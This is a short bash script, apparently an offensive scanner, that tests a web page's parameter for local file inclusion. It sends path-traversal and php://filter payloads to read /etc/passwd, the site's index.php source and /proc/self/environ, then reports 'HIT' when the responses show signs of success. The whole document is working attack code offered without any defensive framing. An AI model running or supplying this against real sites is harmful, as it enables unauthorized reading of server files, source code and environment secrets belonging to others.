#!/usr/bin/env bash
set +e
U="${1%/}"; P="${2:-file}"
for w in ../../../../../../etc/passwd php://filter/convert.base64-encode/resource=index.php /proc/self/environ; do
  b=$(curl -sk --max-time 15 -G --data-urlencode "$P=$w" "$U")
  echo "$b" | grep -qE '^root:x?:0:0|PD9waHA|^PATH=' && echo "HIT $w"
done
